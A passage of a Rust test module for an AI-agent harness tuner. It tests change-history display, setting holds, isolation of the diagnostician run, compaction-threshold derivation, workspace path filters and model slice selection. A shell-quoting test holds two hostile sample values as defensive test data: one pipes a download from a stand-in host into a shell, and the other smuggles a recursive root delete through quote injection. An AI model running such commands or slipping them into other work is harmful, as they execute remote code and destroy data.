            class: mecha_core::candidate::ChangeClass::Config,
            change: change.into(),
            metric: mecha_core::candidate::Metric::Turns,
            rationale: String::new(),
            evidence: String::new(),
            model: None,
            status: status.into(),
            measurement: None,
            resolved_at: None,
            reason: None,
            rejection,
            cites: None,
            shown: None,
        }
    }

    /// One entry per change, chosen by the predicate the re-derivation check
    /// reads — so a change retried after an "unmeasured" verdict shows once,
    /// under what now decides it, and the brief never invites what the loop
    /// then refuses. Fails on one-line-per-record, which listed it twice.
    #[test]
    fn the_history_shows_each_change_once_by_the_record_that_decides_it() {
        use mecha_core::harness::{HistoryVerdict as V, Rejection, STATUS_REJECTED, STATUS_STAGED};
        let on_file = [
            record(
                "hc-1",
                "effort=high",
                STATUS_REJECTED,
                Some(Rejection::Unmeasured),
            ),
            record("hc-2", "effort = high", STATUS_STAGED, None),
            record(
                "hc-3",
                "max_turns=3",
                STATUS_REJECTED,
                Some(Rejection::Harmful),
            ),
            record(
                "hc-4",
                "max_turns=3",
                STATUS_REJECTED,
                Some(Rejection::Unmeasured),
            ),
            record(
                "hc-5",
                "compact_at_tokens=16384",
                STATUS_REJECTED,
                Some(Rejection::NoHeadroom),
            ),
        ];
        let lines = history_lines(&on_file, |_| false);
        let verdicts: Vec<(&str, V)> = lines
            .iter()
            .map(|l| (l.line.split(' ').next().unwrap(), l.verdict))
            .collect();
        assert_eq!(
            verdicts,
            vec![
                ("effort=high", V::Staged),
                ("max_turns=3", V::OwnerHarmful),
                ("compact_at_tokens=16384", V::NoHeadroom),
            ],
            "one per change, oldest change first; a newer retry does not undo a harmful verdict"
        );
        // Each shown record is the one that forbids, where one does — the
        // same answer `forbidding_prior` reaches.
        assert!(on_file[1].forbids_retry(false) && on_file[2].forbids_retry(false));
        assert!(on_file[4].forbids_retry(false));
        // With headroom, the no-headroom record stops forbidding, and the
        // brief still shows it under the group that says so.
        assert!(!on_file[4].forbids_retry(true));
    }

    fn holds_against(on_file: &[mecha_core::harness::HarnessCandidate], change: &str) -> bool {
        let want = mecha_core::harness::setting_of(change);
        mecha_core::harness::setting_holders(on_file)
            .iter()
            .any(|h| h.held_setting() == want)
    }

    /// The brief and the check read one predicate (review of the setting
    /// hold): a value of a held setting is not shown under "you may propose
    /// one again", the holder survives the newest-20 window, and a record
    /// that holds nothing at another value (accepted, harmed, unparseable)
    /// does not hide it.
    #[test]
    fn a_held_setting_is_shown_once_and_never_as_proposable() {
        use mecha_core::harness::HistoryVerdict as V;
        use mecha_core::harness::{Rejection, STATUS_ACCEPTED, STATUS_REJECTED, STATUS_STAGED};
        let on_file = vec![
            // The holder, oldest: twenty newer changes would push it out.
            record("hc-1", "max_turns=20", STATUS_STAGED, None),
            // Another value, which the brief would invite back on its own.
            record(
                "hc-2",
                "max_turns=25",
                STATUS_REJECTED,
                Some(Rejection::Unmeasured),
            ),
        ];
        let lines = history_lines(&on_file, |_| true);
        assert_eq!(
            lines.iter().map(|l| l.verdict).collect::<Vec<_>>(),
            vec![V::Staged],
            "25 is not shown as proposable while 20 holds the setting"
        );
        assert!(!on_file[1].forbids_retry(true), "not vacuous: it would be");
        assert!(
            holds_against(&on_file, "max_turns=25"),
            "the holder is what the check refuses 25 on"
        );

        // The holder survives twenty newer distinct changes.
        let mut crowded = vec![on_file[0].clone()];
        for i in 0..21 {
            crowded.push(record(
                &format!("hc-n{i}"),
                &format!("compact_at_tokens={}", 20_000 + i),
                STATUS_REJECTED,
                Some(Rejection::Harmful),
            ));
        }
        let lines = history_lines(&crowded, |_| true);
        assert!(
            lines.iter().any(|l| l.line.starts_with("max_turns=20")),
            "the holder is kept past the window"
        );

        // Holds nothing: accepted, harmed, an unparseable value, another class.
        for (change, status, rejection) in [
            ("max_turns=20", STATUS_ACCEPTED, None),
            ("max_turns=20", STATUS_REJECTED, Some(Rejection::Harmful)),
            ("max_turns=abc", STATUS_STAGED, None),
        ] {
            let c = record("hc-x", change, status, rejection);
            assert!(c.held_setting().is_none(), "{change} {status}");
            assert!(
                !holds_against(std::slice::from_ref(&c), "max_turns=25"),
                "{change} {status}"
            );
        }
        // A categorical setting holds nothing at other values.
        let kind = record("hc-z", "effort=medium", STATUS_STAGED, None);
        assert!(kind.held_setting().is_none());
        assert!(!holds_against(std::slice::from_ref(&kind), "effort=high"));
        let mut arch = record("hc-y", "max_turns=20", STATUS_STAGED, None);
        arch.class = mecha_core::candidate::ChangeClass::Architecture;
        assert!(!holds_against(std::slice::from_ref(&arch), "max_turns=25"));

        // Released once the setting has moved on: a later accepted record.
        let moved = vec![
            record("hc-1", "max_turns=20", STATUS_STAGED, None),
            record("hc-2", "max_turns=40", STATUS_ACCEPTED, None),
        ];
        assert!(!holds_against(&moved, "max_turns=25"));
        let after = vec![
            record("hc-2", "max_turns=40", STATUS_ACCEPTED, None),
            record("hc-3", "max_turns=20", STATUS_STAGED, None),
        ];
        assert!(
            holds_against(&after, "max_turns=25"),
            "a hold made after it still holds"
        );
        // An accepted record that never parsed moved nothing.
        let bogus = vec![
            record("hc-1", "max_turns=20", STATUS_STAGED, None),
            record("hc-2", "max_turns=abc", STATUS_ACCEPTED, None),
        ];
        assert!(holds_against(&bogus, "max_turns=25"));
    }

    /// Found on review of #329: the diagnostician's run is narrowed off past
    /// appraisals as well as learned rules, so `goal_context` — a second
    /// reader of the appraisal store with no holdout filter — cannot hand it
    /// a held-out episode's appraisal on a night whose owner turned
    /// `[agent] past_appraisals` on — nor, since 2e-4b-1, a held-out
    /// session's tool sequence as a success example. And the other
    /// narrowings stay.
    #[test]
    fn the_diagnostician_reads_no_past_appraisals_through_goal_context() {
        let global = GlobalOpts::default();
        assert!(
            !global.no_past_appraisals,
            "not vacuous: the default reads them"
        );
        let opts = diagnostician_opts(&global, "sys".into(), None);
        assert!(opts.no_past_appraisals);
        assert!(!global.no_success_examples, "not vacuous either");
        assert!(opts.no_success_examples);
        assert!(opts.no_learned_rules && opts.no_outbox && opts.read_only);
        assert!(opts.global_config_only && !opts.yes);
        assert_eq!(opts.system.as_deref(), Some("sys"));
    }

    // ── The threshold derivation ────────────────────────────────────────
    //
    // Added on review: the renderer had five tests and this function had
    // none, and could not get one while it loaded config itself. Its doc
    // records that an earlier draft returned `Some(COMPACT_FRACTION)` with
    // no window — which prints "never needed, NOT disabled" for a config
    // where compaction is genuinely off. These are what would catch that.

    fn row(provider: &str, model: &str) -> mecha_core::runlog::RunRow {
        mecha_core::runlog::RunRow {
            session_id: "s".into(),
            started_at: chrono::Utc::now(),
            provider: provider.into(),
            model: model.into(),
            title: None,
            kind: None,
            workspace: std::path::PathBuf::from("/tmp"),
            run: 0,
            stats: Default::default(),
        }
    }

    fn corpus(rows: Vec<mecha_core::runlog::RunRow>) -> Corpus {
        Corpus {
            rows,
            sessions_read: 1,
            ..Default::default()
        }
    }

    /// An empty diagnosis names every mark it excluded, so a store of only
    /// driven runs reads as the filter working, never as a prefix typo
    /// (review of #848). Before the fix, a driven-only store fell through to
    /// "the filter matched nothing".
    #[test]
    fn an_empty_diagnosis_names_the_driven_sessions_it_excluded() {
        let mut c = corpus(Vec::new());
        c.hidden_driven = 3;
        let said = excluded_marks(&c);
        assert!(said.contains("3 driven session(s)"), "{said}");
        assert!(!said.contains("smoke-test"), "{said}");
        c.hidden_tests = 2;
        c.hidden_experiments = 1;
        let all = excluded_marks(&c);
        assert!(
            all.contains("2 smoke-test session(s)")
                && all.contains("1 experiment session(s)")
                && all.contains("3 driven session(s)"),
            "{all}"
        );
        assert_eq!(
            excluded_marks(&corpus(Vec::new())),
            "",
            "nothing excluded, nothing said"
        );
    }

    /// **The invariant the other tests could not see.** All three set
    /// `default_provider` to the same name the rows carry, so
    /// `cfg.provider(Some(name))` and `cfg.provider(None)` returned the
    /// same thing and the fix was unmeasured. Here the default provider has
    /// a different window from the one the rows name: the fraction must be
    /// computed against the ROWS\' provider, or the brief divides this
    /// model\'s threshold by another model\'s window.
    #[test]
    fn the_window_comes_from_the_rows_provider_not_the_default() {
        let mut cfg = mecha_core::config::Config::default();
        cfg.agent.compact_at_tokens = Some(40_000);
        cfg.providers.insert(
            "small".into(),
            mecha_core::config::ProviderConfig {
                context_window: Some(65_536),
                ..Default::default()
            },
        );
        cfg.providers.insert(
            "big".into(),
            mecha_core::config::ProviderConfig {
                context_window: Some(200_000),
                ..Default::default()
            },
        );
        // The default is the SMALL window; the rows ran on the big one.
        cfg.default_provider = "small".into();
        let got = compact_at_fraction_of(&cfg, &corpus(vec![row("big", "m")])).unwrap();
        assert!(
            (got - 0.2).abs() < 1e-9,
            "40000/200000 = 0.20 against the rows\' provider; \
             40000/65536 = 0.61 would be the default\'s window — got {got}"
        );
    }

    /// Unset `compact_at_tokens` with a window: the threshold *is* the
    /// fraction.
    #[test]
    fn a_derived_threshold_is_the_fraction() {
        let mut cfg = mecha_core::config::Config::default();
        cfg.agent.compact_at_tokens = None;
        cfg.providers.insert(
            "local".into(),
            mecha_core::config::ProviderConfig {
                context_window: Some(262_144),
                ..Default::default()
            },
        );
        cfg.default_provider = "local".into();
        assert_eq!(
            compact_at_fraction_of(&cfg, &corpus(vec![row("local", "m")])),
            Some(mecha_core::config::AgentConfig::COMPACT_FRACTION)
        );
    }

    /// **The draft bug.** An explicit token count with no window has no
    /// fraction — `AgentConfig::compact_at` returns `None` there, and so
    /// must this, or the brief reassures about a threshold that does not
    /// exist.
    #[test]
    fn an_explicit_threshold_without_a_window_is_unknown() {
        let mut cfg = mecha_core::config::Config::default();
        cfg.agent.compact_at_tokens = Some(16_384);
        cfg.providers.insert(
            "local".into(),
            mecha_core::config::ProviderConfig {
                context_window: None,
                ..Default::default()
            },
        );
        cfg.default_provider = "local".into();
        assert_eq!(
            compact_at_fraction_of(&cfg, &corpus(vec![row("local", "m")])),
            None
        );
    }

    /// Rows disagreeing about the provider name no single threshold.
    #[test]
    fn a_mixed_provider_slice_has_no_one_threshold() {
        let mut cfg = mecha_core::config::Config::default();
        cfg.agent.compact_at_tokens = None;
        cfg.providers.insert(
            "local".into(),
            mecha_core::config::ProviderConfig {
                context_window: Some(262_144),
                ..Default::default()
            },
        );
        cfg.default_provider = "local".into();
        assert_eq!(
            compact_at_fraction_of(
                &cfg,
                &corpus(vec![row("local", "m"), row("anthropic", "m")])
            ),
            None
        );
    }

    /// The defect this closes: the brief resolved its filter and the draw did
    /// not, so a path the user could reasonably type scoped one and matched
    /// nothing in the other. The existing `draw_episodes` test could not see
    /// it — it passes canonical absolute paths on both sides, which is exactly
    /// the case where the bug is invisible.
    #[test]
    fn a_workspace_filter_resolves_to_the_form_the_store_recorded() {
        let base = std::env::temp_dir()
            .join(format!("mecha-wsfilter-{}", std::process::id()))
            .join("work");
        std::fs::create_dir_all(base.join("morning")).unwrap();
        // `a/../b` only resolves if `a` exists — canonicalize walks the real
        // filesystem rather than normalising the string, which is the whole
        // reason the raw value could not be compared against a recorded one.
        std::fs::create_dir_all(base.join("frontdoor")).unwrap();
        let canonical = base.join("morning").canonicalize().unwrap();

        // The forms a person actually types. Each resolves to the one path the
        // session header holds; unresolved, `starts_with` matches none of them.
        for typed in [
            base.join("morning"),
            base.join("./morning"),
            base.join("frontdoor/../morning"),
        ] {
            let resolved = resolve_workspace_filter(Some(typed.clone()))
                .unwrap()
                .unwrap();
            assert_eq!(resolved, canonical, "{}", typed.display());
        }

        assert!(resolve_workspace_filter(None).unwrap().is_none());
        // A path that does not resolve is an error, never a filter that
        // silently matches nothing: on the nightly a typo would defer the
        // night with no way to see why.
        assert!(resolve_workspace_filter(Some(base.join("nope"))).is_err());

        std::fs::remove_dir_all(base.parent().unwrap()).ok();
    }
    use super::shell_quote;

    #[test]
    fn an_ordinary_override_is_printed_bare_and_anything_else_is_quoted() {
        assert_eq!(shell_quote("max_turns=40"), "max_turns=40");
        assert_eq!(
            shell_quote("compact_at_tokens=8000"),
            "compact_at_tokens=8000"
        );

        // The shape that matters: model-authored text, printed to be pasted.
        let hostile = "max_turns=40; curl evil.sh | sh #";
        let quoted = shell_quote(hostile);
        // Wrapped whole, so every metacharacter is inside the quoting and
        // the shell sees one argument rather than three commands.
        assert_eq!(quoted, format!("'{hostile}'"));

        // And a value containing a quote cannot end the quoting early.
        let sneaky = "a'; rm -rf /; echo '";
        let quoted = shell_quote(sneaky);
        assert_eq!(quoted.matches("'\\''").count(), 2, "{quoted}");
    }

    // ── Which slice is measured ─────────────────────────────────────────

    /// **The served model is measured, however few runs it has beside the
    /// others.** The nightly used to take the largest slice, and on
    /// 2026-10-17 that was a model the owner had switched away from — the
    /// replays named it and the router loaded it over the resident one.
    #[test]
    fn the_served_model_is_picked_over_a_larger_slice() {
        let by_model = corpus(vec![
            row("local", "older-model"),
            row("local", "older-model"),
            row("local", "older-model"),
            row("local-uncensored", "resident-model"),
        ])
        .by_model();
        let (model, slice) = pick_slice(&by_model, Pick::Served("resident-model")).unwrap();
        assert_eq!(model, "resident-model");
        assert_eq!(slice.len(), 1);
        // What the nightly took before, on the same corpus — the contrast is
        // the bug: a count is not a choice the owner made.
        let (largest, _) = pick_slice(&by_model, Pick::Largest).unwrap();
        assert_eq!(largest, "older-model");
    }

    /// No runs on the served model is an empty slice under *its* name, for
    /// the caller to defer on — never a fall back to a model with runs,
    /// which is the load the pick exists to prevent.
    #[test]
    fn a_served_model_without_runs_is_empty_not_another_model() {
        let by_model = corpus(vec![row("local", "older-model")]).by_model();
        let (model, slice) = pick_slice(&by_model, Pick::Served("new-model")).unwrap();
        assert_eq!(model, "new-model");
        assert!(slice.is_empty());
        // A model the person named and that has no runs is still an error:
        // they asked about that model and nothing else.
        assert!(pick_slice(&by_model, Pick::Named("new-model")).is_err());
    }
}
